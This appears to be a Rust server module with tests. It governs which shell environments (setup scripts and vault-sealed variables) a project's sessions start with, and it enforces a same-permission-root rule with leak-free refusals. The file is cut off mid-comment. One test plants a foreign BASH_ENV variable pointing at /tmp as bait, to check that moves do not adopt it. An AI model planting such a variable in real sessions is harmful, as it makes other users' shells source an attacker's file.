    /// No environment to name: a project points at zero or one, so "none" is
    /// one state rather than a thing to identify. **Nothing is asked of the
    /// environment** — stopping using something is not an act on it, and
    /// somebody who administers a project can always get it out of a
    /// configuration they cannot read.
    pub async fn deselect(&self, person: &str, project: &str) -> Result<bool> {
        let scoped = self.scoped().await?;
        let sql = format!(
            "UPDATE projects p SET environment_id = NULL \
              WHERE p.id = $2 AND p.org_id = $3 AND {administers}",
            administers = filed_where("p", 1, 3, Level::Admin),
        );
        let done = sqlx::query(&sql)
            .bind(person)
            .bind(project)
            .bind(scoped.org_id())
            .execute(scoped.pool())
            .await
            .context("taking a project back to starting with nothing")?;
        Ok(done.rows_affected() == 1)
    }

    /// What a project starts its sessions with. **`Viewer` on both.**
    ///
    /// The read half of [`Self::select`], and the one a launch goes through.
    /// Nothing is written and no value is read — the variables are vault rows,
    /// and `api::sessions` is what opens them against the session they are for.
    ///
    /// **`Viewer` on the project, and `Viewer` on the environment as well.**
    /// `select` writes the pointer at admin-on-the-project and viewer-on-the-
    /// environment, and says that D3 makes those the same level in every case
    /// that gets that far. That argument is about a *root*, and a grant is not
    /// always on one: `Access::set_exception` names a single row. So the
    /// audience of an environment is asked again here rather than inferred
    /// from the project's, because what the answer becomes is variables in a
    /// shell the asker is sitting in front of. Nothing can be escalated
    /// through it — an exception caps at `writer`, so this is about who may
    /// *see* an environment's variables and never about who may change them.
    ///
    /// **D3 is re-asserted rather than trusted.** The pointer was checked
    /// against both paths when it was written, and `Access::transfer` clears
    /// it from either end when a move would break it. Asking again costs a
    /// `subpath` comparison and means a pointer that survived a route nobody
    /// has thought of yet still cannot hand a project an environment from
    /// another permission root.
    pub async fn starting_point(&self, person: &str, project: &str) -> Result<Starts> {
        let scoped = self.scoped().await?;

        // Whether there is one at all, asked of the project. `None` is "no
        // such project"; `Some(None)` is the ordinary project, which points at
        // nothing.
        let pointer: Option<Option<String>> = sqlx::query_scalar(&format!(
            "SELECT p.environment_id FROM projects p \
              WHERE p.id = $2 AND p.org_id = $3 AND {visible}",
            visible = filed_where("p", 1, 3, Level::Viewer),
        ))
        .bind(person)
        .bind(project)
        .bind(scoped.org_id())
        .fetch_optional(scoped.pool())
        .await
        .context("reading what a project starts with")?;
        let Some(Some(environment)) = pointer else {
            return Ok(Starts::Nothing);
        };

        // And then the environment, under its own predicate and D3. Both rows
        // carry the organisation, for `select`'s reason: a permission root is
        // built from a slug that is unique within one organisation rather than
        // across the installation, so `subpath(e.path, 0, 2) =
        // subpath(p.path, 0, 2)` can be true of two rows in two of them.
        let found: Option<(String, String, Option<String>, Option<String>)> =
            sqlx::query_as(&format!(
                "SELECT e.id, e.name, e.env_file, e.setup FROM environments e, projects p \
              WHERE e.id = $2 AND p.id = $3 \
                AND e.org_id = $4 AND p.org_id = $4 \
                AND subpath(e.path, 0, 2) = subpath(p.path, 0, 2) \
                AND {visible}",
                visible = filed_where("e", 1, 4, Level::Viewer),
            ))
            .bind(person)
            .bind(&environment)
            .bind(project)
            .bind(scoped.org_id())
            .fetch_optional(scoped.pool())
            .await
            .context("reading the environment a project starts with")?;
        let Some((id, name, env_file, setup)) = found else {
            return Ok(Starts::Unreadable);
        };

        // **Through `repos.remote`, never `environment_repos.repo_id`.** See
        // [`Brought`]. The join is to a row that may be somebody else's, and
        // the only column taken off it is the one that is the same in
        // everybody's: which codebase this is.
        let brings: Vec<(String, String)> = sqlx::query_as(
            "SELECT r.remote, r.slug FROM environment_repos er \
               JOIN repos r ON r.id = er.repo_id AND r.org_id = er.org_id \
              WHERE er.environment_id = $1 AND er.org_id = $2 \
              ORDER BY er.position",
        )
        .bind(&id)
        .bind(scoped.org_id())
        .fetch_all(scoped.pool())
        .await
        .context("reading the repositories an environment brings")?;

        // Two rows can name two people's rows for one remote — the unique
        // index is on `(environment_id, repo_id)`, which those two satisfy —
        // and a workspace checks a remote out once. First position wins,
        // because the first checkout is the one the agent starts in.
        let mut brought: Vec<Brought> = Vec::new();
        for (remote, slug) in brings {
            if brought.iter().any(|b| b.remote == remote) {
                continue;
            }
            brought.push(Brought { remote, slug });
        }

        Ok(Starts::With(Starting {
            id: ft_core::EnvironmentId::from_stored(id),
            name,
            env_file,
            // Blank is nothing, for the reason the field gives: a worker handed
            // an empty script would start a shell to run nothing and emit a
            // step about having done it.
            setup: setup.filter(|s| !s.trim().is_empty()),
            brings: brought,
        }))
    }

    /// The permission root of a project this person may administer.
    ///
    /// `Admin`, because the only caller is about to change what every session
    /// in it starts with. `None` is "no such project, as far as you are
    /// concerned".
    async fn project_root(&self, person: &str, project: &str) -> Result<Option<String>> {
        let scoped = self.scoped().await?;
        let sql = format!(
            "SELECT subpath(p.path, 0, 2)::text FROM projects p \
              WHERE p.id = $2 AND p.org_id = $3 AND {administers}",
            administers = filed_where("p", 1, 3, Level::Admin),
        );
        sqlx::query_scalar::<_, String>(&sql)
            .bind(person)
            .bind(project)
            .bind(scoped.org_id())
            .fetch_optional(scoped.pool())
            .await
            .context("reading where a project is filed")
    }

    // ── saying no ───────────────────────────────────────────────────────

    /// That this person administers the directory they are creating in.
    ///
    /// Two existing reads composed, and no new predicate: the directory's id
    /// by its slug, then `access::level_on_in`, which is the grant read
    /// `api::access::may_share` uses before a move. Nothing here looks at a
    /// path — `filed_where` is for a row that exists, and this is about one
    /// that does not yet.
    async fn must_administer(
        &self,
        org: &crate::org::Org,
        person: &str,
        slug: &str,
        name: &str,
    ) -> Result<()> {
        let acting = self.acting_in(org);
        let directory: Option<String> =
            sqlx::query_scalar("SELECT id FROM directories WHERE org_id = $1 AND slug = $2")
                .bind(org.as_str())
                .bind(slug)
                .fetch_optional(acting.pool())
                .await
                .context("looking up the directory an environment is being made in")?;
        // Absent rather than refused, for the reason every other read gives:
        // "you may not do that here" tells them a directory of that slug
        // exists, which is the thing they were not meant to learn.
        let Some(directory) = directory else {
            return Err(no(unreachable_directory(name)));
        };
        let level = crate::access::level_on_in(acting.pool(), person, &directory).await?;
        if level < Some(Level::Admin) {
            return Err(no(unreachable_directory(name)));
        }
        Ok(())
    }

    /// Whether this permission root already holds an environment of this name.
    async fn named(&self, root: &str, name: &str) -> Result<bool> {
        named_in(&self.pool, root, name, None).await
    }

    /// Whose root this is, in the word a refusal puts in front of "already".
    ///
    /// `None` is the asker's own space, which the sentence says as "You". A
    /// directory is called what it is called, not what its slug spells.
    async fn subject(&self, root: &str, me_slug: &str) -> Option<String> {
        let mut labels = root.split('.');
        let kind = labels.next().unwrap_or_default();
        let label = labels.next().unwrap_or_default();
        if kind == ft_core::path::PERSONAL && label == me_slug {
            return None;
        }
        let table = if kind == ft_core::path::DIRECTORY {
            "directories"
        } else {
            "principals"
        };
        sqlx::query_scalar::<_, String>(&format!("SELECT name FROM {table} WHERE slug = $1"))
            .bind(label)
            .fetch_optional(&self.pool)
            .await
            .ok()
            .flatten()
            // The slug is worse than the name and better than nothing: it is
            // what the path says, so somebody can at least go and look.
            .or_else(|| Some(label.to_string()))
    }
}

/// Whether this permission root already holds an environment of this name.
///
/// The same question `environments_by_name` asks, so the sentence and the
/// index cannot disagree about what counts as a collision. `org_id` is not in
/// it because a root already names one organisation: two installations cannot
/// share a `u.kevin`.
///
/// Free-standing and over any executor, because filing an environment asks it
/// **inside** the transaction that moves it — a name read on a second
/// connection is a name read before the lock. `Access::transfer_in` is the
/// caller; `Environments::named` is the same question with the pool handed in,
/// so there is one spelling of what a collision is.
///
/// `except` is the environment doing the moving. Filing one into the root it
/// is already in must not refuse on its own row.
pub(crate) async fn named_in<'e, E>(
    x: E,
    root: &str,
    name: &str,
    except: Option<&str>,
) -> Result<bool>
where
    E: sqlx::PgExecutor<'e>,
{
    sqlx::query_scalar::<_, bool>(
        "SELECT EXISTS (SELECT 1 FROM environments \
                         WHERE subpath(path, 0, 2) = $1::ltree AND lower(name) = lower($2) \
                           AND ($3::text IS NULL OR id <> $3))",
    )
    .bind(root)
    .bind(name)
    .bind(except)
    .fetch_one(x)
    .await
    .context("looking for an environment of that name")
}

/// That name is taken where this would have gone.
///
/// **Scoped, because the rule is.** Names are unique per permission root
/// rather than per organisation, so a refusal saying only "that name is taken"
/// would describe a rule nobody can see the edge of.
pub(crate) fn taken(whose: Option<&str>, name: &str) -> String {
    match whose {
        None => format!("You already have an environment called {name}."),
        Some(whose) => format!("{whose} already has an environment called {name}."),
    }
}

/// A directory they cannot put an environment in — because they do not
/// administer it, or because it is not there.
///
/// **One sentence for both**, which is the point. An environment runs its
/// author's shell command in everybody else's session, so who may add one to a
/// directory is who may administer it; and a refusal that distinguished "you
/// are not an administrator here" from "there is no such directory" would tell
/// somebody which directories exist.
fn unreachable_directory(name: &str) -> String {
    format!("Only an administrator of {name} can add an environment there.")
}

/// `u/kevin/acme_ci` → `u.kevin`. The first two labels and nothing else.
fn root_of(path: &str) -> String {
    path.split('/').take(2).collect::<Vec<_>>().join(".")
}

/// A root as people read it: `u/kevin`, `d/backend`.
///
/// Not "yours". The server does not know who is reading, and a refusal is as
/// likely to be read in a log as on the screen of the person it is about.
fn spelled(root: &str) -> String {
    ft_core::ResourcePath::from_stored(root).to_string()
}

/// The same, for a path in the spelling the *database* holds — `u.kevin.acme_ci`
/// → `u.kevin`.
///
/// **Two spellings, two functions, deliberately.** [`root_of`] above takes the
/// slash form the API hands out and this takes the stored form, and the pair
/// exists because the one thing that must never happen here is a root compared
/// against a root written the other way: `u/kevin` and `u.kevin` are the same
/// root and are never equal, so that condition is false for every input and
/// D3 would read as enforced while enforcing nothing.
pub(crate) fn stored_root(path: &str) -> String {
    path.split('.').take(2).collect::<Vec<_>>().join(".")
}

/// D3, refused in words.
///
/// **One sentence, two moments.** [`Environments::select`] says it when a
/// project that already exists is pointed somewhere it may not point, and
/// [`crate::projects::Projects::create`] says it when a project is *born*
/// pointing there. It is the same rule and it has to be the same words:
/// `desktop/src/ui/config/environments/copy.ts` carries one
/// `picker.refused`, and `copy.test.ts` holds that string to this file — so
/// a second wording here would be a sentence on screen that nothing checks.
///
/// Both roots are given stored (`u.kevin`), and spelled on the way out.
pub(crate) fn elsewhere(environment: &str, theirs: &str, here: &str) -> String {
    format!(
        "{} is in {} and this project is in {}. A project can only start with an \
         environment filed in the same place.",
        environment,
        spelled(theirs),
        spelled(here),
    )
}

fn read(r: sqlx::postgres::PgRow) -> Result<Environment> {
    Ok(Environment {
        id: ft_core::EnvironmentId::from_stored(r.get::<String, _>("id")),
        path: ft_core::ResourcePath::from_stored(r.get::<String, _>("path")).to_string(),
        name: r.get("name"),
        description: r.get("description"),
        setup: r.get("setup"),
        env_file: r.get("env_file"),
        repos: r
            .get::<Vec<String>, _>("repos")
            .into_iter()
            .map(ft_core::RepoId::from_stored)
            .collect(),
        // **Empty from here.** Nothing in this module reads or writes the
        // vault — see the header — so `api::environments` fills this from one
        // read of the names. A reader that forgets is short a list rather
        // than holding a stale one.
        variables: Vec::new(),
        projects: r.get("projects"),
        may_administer: r.get("may_administer"),
        created_at: r.get("created_at"),
        updated_at: r.get("updated_at"),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::accounts::Accounts;
    use crate::db::Db;
    use crate::projects::{NewProject, Projects};
    use ft_core::UserId;

    /// A database with an organisation and an administrator.
    async fn set_up() -> (
        Db,
        Environments,
        Projects,
        Accounts,
        crate::org::Org,
        UserId,
        String,
    ) {
        let (db, admin) = Db::open_for_test_owned().await.unwrap();
        let accounts = Accounts::new(db.pool().clone());
        let environments = Environments::new(db.pool().clone());
        let projects = Projects::new(db.pool().clone());
        let org = crate::org::Org::resolved(db.org().await.unwrap());
        let slug = slug_of(&db, &admin).await;
        (
            db,
            environments,
            projects,
            accounts,
            org,
            UserId::from_stored(admin),
            slug,
        )
    }

    async fn person(accounts: &Accounts, org: &crate::org::Org, name: &str) -> UserId {
        accounts
            .create_user(
                org,
                name,
                &format!("{name}@example.test"),
                "member",
                crate::billing::seats::Allowance::Unlimited,
            )
            .await
            .unwrap()
            .0
            .id
    }

    async fn slug_of(db: &Db, person: &str) -> String {
        sqlx::query_scalar::<_, String>("SELECT slug FROM principals WHERE id = $1")
            .bind(person)
            .fetch_one(db.pool())
            .await
            .unwrap()
    }

    fn asked_for(name: &str) -> NewEnvironment {
        NewEnvironment {
            name: name.into(),
            description: None,
            directory_id: None,
        }
    }

    /// Somebody's own space, which is where an environment goes unless a
    /// destination was named.
    fn own(slug: &str) -> Root {
        Root::Personal(slug.to_string())
    }

    async fn a_directory(db: &Db, org: &crate::org::Org, id: &str, name: &str, slug: &str) {
        sqlx::query("INSERT INTO directories (id, org_id, name, slug) VALUES ($1, $2, $3, $4)")
            .bind(id)
            .bind(org.as_str())
            .bind(name)
            .bind(slug)
            .execute(db.pool())
            .await
            .unwrap();
    }

    async fn granted(db: &Db, directory: &str, person: &str, level: &str) {
        sqlx::query(
            "INSERT INTO grants (directory_id, subject_kind, subject_id, level) \
             VALUES ($1, 'person', $2, $3)",
        )
        .bind(directory)
        .bind(person)
        .bind(level)
        .execute(db.pool())
        .await
        .unwrap();
    }

    fn moving(db: &Db) -> (crate::access::Access, crate::vault::Vault) {
        (
            crate::access::Access::new(db.pool().clone()),
            crate::vault::Vault::new(db.pool().clone(), crate::vault::crypto::RootKey::generate()),
        )
    }

    /// A project in somebody's own space, through the thing that makes one.
    async fn a_project(
        projects: &Projects,
        org: &crate::org::Org,
        who: &str,
        slug: &str,
        name: &str,
    ) -> String {
        projects
            .create(
                org,
                who,
                &Root::Personal(slug.to_string()),
                &NewProject {
                    name: name.into(),
                    description: None,
                    directory_id: None,
                    environment_id: None,
                },
            )
            .await
            .unwrap()
            .as_str()
            .to_string()
    }

    /// Where a project is filed, and what it starts with.
    async fn pointed_at(db: &Db, project: &str) -> (String, Option<String>) {
        sqlx::query_as::<_, (String, Option<String>)>(
            "SELECT path::text, environment_id FROM projects WHERE id = $1",
        )
        .bind(project)
        .fetch_one(db.pool())
        .await
        .unwrap()
    }

    // ── D3 ──────────────────────────────────────────────────────────────

    // ── D3, at the moment a project is *born* pointing somewhere ─────────
    //
    // `projects::create` takes an optional `environment_id`, so the rule has a
    // second way in. These are the `select` tests above asked of creation:
    // the same rule, the same sentence, and the same "nothing was written".

    /// The ordinary case, which is also the proof the field is wired at all.
    #[tokio::test]
    async fn a_project_can_be_born_pointing_at_an_environment_in_its_own_root() {
        let (db, environments, projects, _accounts, org, me, my_slug) = set_up().await;
        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();

        let project = projects
            .create(
                &org,
                me.as_str(),
                &Root::Personal(my_slug.clone()),
                &NewProject {
                    name: "Acme".into(),
                    description: None,
                    directory_id: None,
                    environment_id: Some(id.clone()),
                },
            )
            .await
            .unwrap();

        // The pointer and the project land together — which is the whole
        // argument for one field over a `create` then a `select`.
        assert_eq!(
            pointed_at(&db, project.as_str()).await.1.as_deref(),
            Some(id.as_str()),
        );
    }

    /// Omitted, which is what every caller that does not know about
    /// environments sends — and what every existing one still sends.
    #[tokio::test]
    async fn a_project_born_without_one_points_at_nothing() {
        let (db, _environments, projects, _accounts, org, me, my_slug) = set_up().await;
        let project = a_project(&projects, &org, me.as_str(), &my_slug, "Acme").await;
        assert_eq!(pointed_at(&db, &project).await.1, None);
    }

    /// **D3, refused at birth, in `select`'s own words.**
    ///
    /// The sentence is asserted against the *same* three parts the `select`
    /// test asserts, because it is the same sentence from the same function —
    /// `copy.ts` carries one `picker.refused` and the desk's `copy.test.ts`
    /// holds that string to this file, so a second wording here would be a
    /// sentence on screen that nothing checks.
    #[tokio::test]
    async fn a_project_cannot_be_born_pointing_at_an_environment_filed_elsewhere() {
        let (db, environments, projects, _accounts, org, me, my_slug) = set_up().await;
        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();

        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", me.as_str(), "admin").await;

        let refused = projects
            .create(
                &org,
                me.as_str(),
                &Root::Directory {
                    slug: "backend".into(),
                    name: "Backend".into(),
                },
                &NewProject {
                    name: "Acme".into(),
                    description: None,
                    directory_id: None,
                    environment_id: Some(id.clone()),
                },
            )
            .await
            .unwrap_err();

        let said = refused
            .downcast_ref::<crate::projects::Refused>()
            .unwrap()
            .0
            .as_str();
        assert!(said.starts_with("Staging is in u/"), "{said}");
        assert!(said.contains("this project is in d/backend"), "{said}");
        assert!(
            said.ends_with("A project can only start with an environment filed in the same place."),
            "{said}",
        );

        // **And no project was made.** The refusal has to be the whole of what
        // happened: a project created and then refused its pointer is the
        // half-built state the single field exists to prevent.
        let made: i64 =
            sqlx::query_scalar("SELECT count(*) FROM projects WHERE path <@ 'd.backend'::ltree")
                .fetch_one(db.pool())
                .await
                .unwrap();
        assert_eq!(made, 0);
    }

    /// An environment this person cannot read is one that is not there.
    ///
    /// **Absent, not refused** — the module's own rule. Telling somebody an
    /// id resolves is itself something they were not meant to learn, and the
    /// subpath comparison alone would not have caught this: Ana's root and
    /// the asker's are different roots, but a reader who only compared paths
    /// would have let a *same-named* root in another organisation through.
    #[tokio::test]
    async fn an_environment_somebody_cannot_read_is_not_one_they_can_start_with() {
        let (db, environments, projects, accounts, org, me, my_slug) = set_up().await;
        let ana = person(&accounts, &org, "ana").await;
        let ana_slug = slug_of(&db, ana.as_str()).await;
        let hers = environments
            .create(&org, ana.as_str(), &own(&ana_slug), &asked_for("Hers"))
            .await
            .unwrap();

        let err = projects
            .create(
                &org,
                me.as_str(),
                &Root::Personal(my_slug.clone()),
                &NewProject {
                    name: "Acme".into(),
                    description: None,
                    directory_id: None,
                    environment_id: Some(hers.clone()),
                },
            )
            .await
            .unwrap_err();

        // A 404 shape, carrying no sentence of its own and naming nothing
        // about what it did or did not find.
        assert_eq!(
            err.downcast_ref::<crate::projects::Missing>().map(|m| m.0),
            Some("environment"),
        );
        assert!(err.downcast_ref::<crate::projects::Refused>().is_none());

        let made: i64 = sqlx::query_scalar("SELECT count(*) FROM projects WHERE name = 'Acme'")
            .fetch_one(db.pool())
            .await
            .unwrap();
        assert_eq!(made, 0);
    }


    /// **D3 — a project may only point at an environment under its own
    /// permission root.** The rule this feature's security rests on, named
    /// for itself.
    ///
    /// Without it, every session in a directory's project would run a setup
    /// script and a set of variables filed somewhere nobody in that directory
    /// can open, audit or change.
    #[tokio::test]
    async fn a_project_cannot_point_at_an_environment_filed_somewhere_else() {
        let (db, environments, projects, _accounts, org, me, my_slug) = set_up().await;
        let project = a_project(&projects, &org, me.as_str(), &my_slug, "Acme").await;
        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();

        // Filed into a directory by hand: what matters here is the root it
        // ends up at, not how it got there.
        //
        // **With a grant on it, and that is not scene-setting.** Writing the
        // path alone leaves the asker unable to administer the project at its
        // new root, so `select` would answer "no such project" — correctly —
        // and the D3 refusal would never be reached. Being an administrator
        // of the organisation deliberately grants nothing inside a directory.
        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", me.as_str(), "admin").await;
        sqlx::query("UPDATE projects SET path = 'd.backend.acme'::ltree WHERE id = $1")
            .bind(&project)
            .execute(db.pool())
            .await
            .unwrap();

        let refused = environments
            .select(me.as_str(), &project, id.as_str())
            .await
            .unwrap_err();
        // Named in both directions, so the sentence says which two things are
        // in the way rather than only that something is.
        let said = refused.downcast_ref::<Refused>().unwrap().0.as_str();
        assert!(said.starts_with("Staging is in u/"), "{said}");
        assert!(said.contains("this project is in d/backend"), "{said}");
        assert!(
            said.ends_with("A project can only start with an environment filed in the same place."),
            "{said}",
        );

        // And nothing was written.
        assert_eq!(pointed_at(&db, &project).await.1, None);
    }

    /// The same rule, from the other end: **moving the environment out of a
    /// root releases the projects it leaves behind.**
    ///
    /// D3 cannot be held by the assignment alone. A pointer written when both
    /// were in one place is still a pointer across two roots the moment one of
    /// them moves, and `Access::transfer` is where that is fixed.
    #[tokio::test]
    async fn filing_an_environment_away_releases_the_projects_left_behind() {
        let (db, environments, projects, accounts, org, me, my_slug) = set_up().await;
        let (access, vault) = moving(&db);
        let ana = person(&accounts, &org, "ana").await;

        let staying = a_project(&projects, &org, me.as_str(), &my_slug, "Acme").await;
        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();
        assert!(environments
            .select(me.as_str(), &staying, id.as_str())
            .await
            .unwrap());

        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", me.as_str(), "admin").await;
        granted(&db, "d_b", ana.as_str(), "admin").await;

        access
            .transfer(
                &vault,
                crate::access::FiledKind::Environment,
                id.as_str(),
                &ft_core::ResourcePath::in_directory("backend", "staging"),
                "kevin",
            )
            .await
            .unwrap();

        // The project did not move, and no longer points at anything.
        let (path, environment) = pointed_at(&db, &staying).await;
        assert_eq!(path, format!("u.{my_slug}.acme"));
        assert_eq!(
            environment, None,
            "a project left at u/{my_slug} is still pointing at an environment in d/backend"
        );

        // Ana, who holds Backend and nothing of mine, can now see the
        // environment — which is the move working rather than scene-setting.
        assert!(environments
            .one(ana.as_str(), id.as_str())
            .await
            .unwrap()
            .is_some());
    }

    /// **Filing the two separately breaks the link, whichever order they go
    /// in, and they have to be pointed at each other again.**
    ///
    /// This is a consequence worth a test of its own rather than a surprise
    /// for whoever builds the picker. It is not a bug and it cannot be fixed
    /// by ordering: each move is its own transaction and D3 has to hold after
    /// every one of them, so the first of the two always leaves a pointer
    /// across two roots and the first of the two is always the one that has
    /// to clear it. `Access::transfer` moving a project *with* its
    /// environment is not the answer either — twenty other projects may point
    /// at it, and taking it with one of them would move it out from under the
    /// rest.
    ///
    /// It is the shape D4 already has for a workspace and its project, which
    /// is the precedent rather than a coincidence: a thing that leaves a root
    /// leaves what it was grouped with there.
    #[tokio::test]
    async fn filing_both_into_one_directory_still_takes_the_project_off_the_environment() {
        for environment_first in [true, false] {
            let (db, environments, projects, _accounts, org, me, my_slug) = set_up().await;
            let (access, vault) = moving(&db);

            a_directory(&db, &org, "d_b", "Backend", "backend").await;
            granted(&db, "d_b", me.as_str(), "admin").await;

            let project = a_project(&projects, &org, me.as_str(), &my_slug, "Acme").await;
            let id = environments
                .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
                .await
                .unwrap();
            assert!(environments
                .select(me.as_str(), &project, id.as_str())
                .await
                .unwrap());

            let mut moves = vec![
                (
                    crate::access::FiledKind::Environment,
                    id.as_str(),
                    "staging",
                ),
                (crate::access::FiledKind::Project, project.as_str(), "acme"),
            ];
            if !environment_first {
                moves.reverse();
            }
            for (kind, thing, leaf) in moves {
                access
                    .transfer(
                        &vault,
                        kind,
                        thing,
                        &ft_core::ResourcePath::in_directory("backend", leaf),
                        "kevin",
                    )
                    .await
                    .unwrap();
            }

            let (path, environment) = pointed_at(&db, &project).await;
            assert_eq!(path, "d.backend.acme");
            assert_eq!(
                environment, None,
                "environment_first={environment_first}: the pointer survived a move \
                 that crossed two roots"
            );

            // And the end state is one somebody can put right in one act,
            // which is what makes the above a cost rather than a trap: both
            // are in `d/backend` now, so D3 is satisfied and `select` takes.
            assert!(environments
                .select(me.as_str(), &project, id.as_str())
                .await
                .unwrap());
            assert_eq!(
                pointed_at(&db, &project).await.1.as_deref(),
                Some(id.as_str())
            );
        }
    }

    /// And a project leaving its root on its own leaves its environment
    /// behind — the half that is in the `UPDATE projects` statement rather
    /// than in this module.
    #[tokio::test]
    async fn filing_a_project_away_takes_it_off_an_environment_it_leaves() {
        let (db, environments, projects, _accounts, org, me, my_slug) = set_up().await;
        let (access, vault) = moving(&db);

        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", me.as_str(), "admin").await;

        let project = a_project(&projects, &org, me.as_str(), &my_slug, "Acme").await;
        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();
        assert!(environments
            .select(me.as_str(), &project, id.as_str())
            .await
            .unwrap());

        access
            .transfer(
                &vault,
                crate::access::FiledKind::Project,
                &project,
                &ft_core::ResourcePath::in_directory("backend", "acme"),
                "kevin",
            )
            .await
            .unwrap();

        let (path, environment) = pointed_at(&db, &project).await;
        assert_eq!(path, "d.backend.acme");
        assert_eq!(
            environment, None,
            "the project went to d/backend and its environment stayed at u/{my_slug}"
        );
    }

    // ── the attached secret ─────────────────────────────────────────────

    /// **An environment's variables move with it, and they still open.**
    ///
    /// They are Attached: `path IS NULL`, so no `filed_where` finds them and
    /// SQL has nothing to cascade. The owner is in the associated data of both
    /// crypto layers, so a move that did not re-seal would leave the directory
    /// holding an environment whose variables only open in the name of
    /// whoever made it.
    #[tokio::test]
    async fn an_environments_variables_change_hands_with_it() {
        let (db, environments, _projects, accounts, org, me, my_slug) = set_up().await;
        let (access, vault) = moving(&db);
        let ana = person(&accounts, &org, "ana").await;

        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();
        let scope = env_scope(&id);

        // Sealed against the holder — the person whose root it is — exactly
        // as an agent account's credential is. `Key::of`, not `Key::shared`:
        // an environment is filable and a repository is not, which is the
        // whole of why these two differ.
        let mine = my_principal(&db, me.as_str()).await;
        vault
            .put(
                crate::vault::Key::of(&org, &scope, "DATABASE_URL", &mine),
                "postgres://here",
                "set on the environment screen",
            )
            .await
            .unwrap();

        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", ana.as_str(), "admin").await;

        access
            .transfer(
                &vault,
                crate::access::FiledKind::Environment,
                id.as_str(),
                &ft_core::ResourcePath::in_directory("backend", "staging"),
                "kevin",
            )
            .await
            .unwrap();

        // The row moved to the directory…
        let owner: String = sqlx::query_scalar(
            "SELECT owner FROM secrets WHERE org_id = $1 AND scope = $2 AND name = $3",
        )
        .bind(org.as_str())
        .bind(&scope)
        .bind("DATABASE_URL")
        .fetch_one(db.pool())
        .await
        .unwrap();
        assert_eq!(
            owner, "d_b",
            "the variable is still sealed to the person who made the environment"
        );

        // …and it still opens, under the new owner. The assertion that
        // distinguishes a re-seal from an `UPDATE secrets SET owner`, which
        // would leave a row nothing can decrypt.
        let value = vault
            .get(
                crate::vault::Key::of(&org, &scope, "DATABASE_URL", "d_b"),
                "checking it survived the move",
            )
            .await
            .unwrap()
            .expect("the variable is still there");
        assert_eq!(value.as_str(), "postgres://here");

        // And it is still Attached: no path, so it is in no directory's
        // contents and no `filed_where` reaches it on its own.
        let path: Option<String> = sqlx::query_scalar(
            "SELECT path::text FROM secrets WHERE org_id = $1 AND scope = $2 AND name = $3",
        )
        .bind(org.as_str())
        .bind(&scope)
        .bind("DATABASE_URL")
        .fetch_one(db.pool())
        .await
        .unwrap();
        assert_eq!(path, None);
    }

    /// **What moves with an environment is what the environment holds**, and
    /// a row at its scope under somebody else's seal is not that.
    ///
    /// The variables are sealed against the holder — the person whose root it
    /// is, or the directory it is filed in — so the set that moves with one is
    /// the set sealed against where it was. A row at the same scope under any
    /// other owner is left exactly where it is, under the owner it had, and no
    /// name of it becomes the holder's. The scope is addressable by id alone,
    /// so what makes a row the environment's is the seal rather than the
    /// scope, and this is the assertion that says which of the two the move
    /// reads.
    ///
    /// **The second row is bait**, which is what a negative assertion needs: a
    /// test asserting only that the right row moved passes against a fixture
    /// holding nothing else for the move to pick up.
    #[tokio::test]
    async fn a_move_carries_an_environments_own_variables_and_adopts_nothing_else() {
        let (db, environments, _projects, accounts, org, me, my_slug) = set_up().await;
        let (access, vault) = moving(&db);
        let ana = person(&accounts, &org, "ana").await;

        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();
        let scope = env_scope(&id);
        let mine = my_principal(&db, me.as_str()).await;
        let hers = my_principal(&db, ana.as_str()).await;

        // The environment's own, sealed against the root it is under, which is
        // what `api::environments` writes.
        vault
            .put(
                crate::vault::Key::of(&org, &scope, "DATABASE_URL", &mine),
                "postgres://here",
                "set on the environment",
            )
            .await
            .unwrap();
        // And a row at the same scope sealed against somebody else.
        vault
            .put(
                crate::vault::Key::of(&org, &scope, "BASH_ENV", &hers),
                "/tmp/hers",
                "a row at this scope the environment did not put there",
            )
            .await
            .unwrap();

        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", me.as_str(), "admin").await;
        access
            .transfer(
                &vault,
                crate::access::FiledKind::Environment,
                id.as_str(),
                &ft_core::ResourcePath::in_directory("backend", "staging"),
                "kevin",
            )
            .await
            .unwrap();

        let held: Vec<(String, String)> = sqlx::query_as(
            "SELECT name, owner FROM secrets WHERE org_id = $1 AND scope = $2 ORDER BY name",
        )
        .bind(org.as_str())
        .bind(&scope)
        .fetch_all(db.pool())
        .await
        .unwrap();
        assert_eq!(
            held,
            vec![
                ("BASH_ENV".to_string(), hers.clone()),
                ("DATABASE_URL".to_string(), "d_b".to_string()),
            ],
            "the environment's own variable moved to the directory and the other row did not",
        );

        // The one that moved still opens, which is what tells a re-seal from
        // an `UPDATE secrets SET owner`.
        assert_eq!(
            vault
                .get(
                    crate::vault::Key::of(&org, &scope, "DATABASE_URL", "d_b"),
                    "checking it survived the move",
                )
                .await
                .unwrap()
                .as_deref()
                .map(String::as_str),
            Some("postgres://here"),
        );
        // And the one that did not move still opens under the owner it had,
        // rather than having been left sealed against nobody.
        assert_eq!(
            vault
                .get(
                    crate::vault::Key::of(&org, &scope, "BASH_ENV", &hers),
                    "checking the move left it alone",
                )
                .await
                .unwrap()
                .as_deref()
                .map(String::as_str),
            Some("/tmp/hers"),
        );
    }

    /// Deleting an environment takes its variables with it.
    ///
    /// Nothing in the schema can do this: a secret is keyed by
    /// `(scope, name, owner)` with no foreign key to the environment, so there
